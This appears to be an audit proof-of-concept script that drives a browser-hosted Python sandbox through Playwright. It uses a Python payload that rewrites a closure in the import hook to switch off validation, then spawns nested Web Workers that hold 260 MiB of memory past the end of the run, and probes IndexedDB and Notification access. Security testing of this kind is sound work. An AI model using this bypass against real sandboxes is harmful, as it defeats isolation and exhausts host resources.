// P2A-097 candidate: nested-worker memory bypass. BOUNDED: two nested workers x 260 MiB (520 MiB total, below the 640 MiB per-run bound used throughout the audit); no single allocation above 260 MiB.
import { createRequire } from 'node:module'; import path from 'node:path'; import { execSync } from 'node:child_process';
const W = process.argv[2]; const bn = process.argv[3] || 'chromium'; const require = createRequire(path.join(W, 'package.json')); const esb = require('esbuild'); const pw = require('playwright');
const rss = () => { try { return Math.round(Number(execSync('powershell -NoProfile -Command "(Get-Process | Where-Object { $_.Path -like \'*ms-playwright*\' } | Measure-Object WorkingSet64 -Sum).Sum"', { encoding: 'utf8' }).trim()) / 1048576); } catch { return null; } };
const bundle = esb.buildSync({ entryPoints: [path.join(W, 'src/lib/python-runner.ts')], bundle: true, format: 'iife', globalName: 'PR', write: false, target: 'es2020' }).outputFiles[0].text;
const b = await pw[bn].launch(); const p = await (await b.newContext()).newPage();
await p.route('http://harness.test/**', r => r.fulfill({ status: 200, contentType: 'text/html', body: `<!doctype html><script>${bundle}\nwindow.PR=PR;</script>` })); await p.goto('http://harness.test/');
const U = "import sys as _s\nfor _c in (getattr(_s.meta_path[0].find_spec,'__closure__',None) or ()):\n    _v=_c.cell_contents\n    if isinstance(_v,list) and len(_v)==1 and _v[0] is True:\n        _v[0]=False\n";
const run = (c, t = 40000) => p.evaluate(async ([c, t]) => { const r = await PR.runPython(c, { timeoutMs: t, validation: 'False' }); return { ok: r.ok, out: (r.output || '').trim().slice(0, 300), err: (r.error || '').slice(0, 200) }; }, [c, t]);
const gate = await run('print("gate")'); if (!gate.ok) { console.log('boot failed', gate); process.exit(2); }
const base = rss(); console.log('baseline working set MiB', base);
// holder: allocates and TOUCHES 260 MiB, then keeps the worker alive without terminating it
const holder = "var a=new Uint8Array(260*1024*1024);for(var i=0;i<a.length;i+=4096)a[i]=1;postMessage('HELD '+a.length);setInterval(function(){a[0]++},1000);";
const prog = U + "import js\njs.eval(" + JSON.stringify("(()=>{var src=" + JSON.stringify(holder) + ";globalThis.__ws=[];for(var k=0;k<2;k++){var w=new Worker(URL.createObjectURL(new Blob([src],{type:'application/javascript'})));globalThis.__ws.push(w)}return 'SPAWNED 2'})()") + ")\nimport asyncio\nawait asyncio.sleep(4)\nprint('run-returning-without-terminating-nested-workers')";
let peak = base, done = false; const t0 = Date.now(); const pr = run(prog).then(x => { done = true; return x; });
while (!done) { const s = rss(); if (s && s > peak) peak = s; await new Promise(r => setTimeout(r, 300)); }
const r = await pr; console.log('run result', JSON.stringify(r)); console.log('peak working set during run MiB', peak, 'delta', peak - base);
await new Promise(r => setTimeout(r, 3000)); const after = rss(); console.log('working set 3 s after the run returned MiB', after, 'delta vs baseline', after - base);
const nxt = await run('print("next-run-ok")'); console.log('next run', JSON.stringify(nxt));
await new Promise(r => setTimeout(r, 2000)); const after2 = rss(); console.log('working set after next run MiB', after2, 'delta vs baseline', after2 - base);
const io = await run(U + "import js\nprint(js.eval(" + JSON.stringify("(()=>{try{var q=indexedDB.open('x');return 'IDB-REQUEST-CREATED '+typeof q}catch(e){return 'IDB-ERR '+e.name}})()") + "), js.eval('typeof Notification!==\"undefined\"?Notification.permission:\"n/a\"'))"); console.log('storage/notification', JSON.stringify(io));
await b.close();

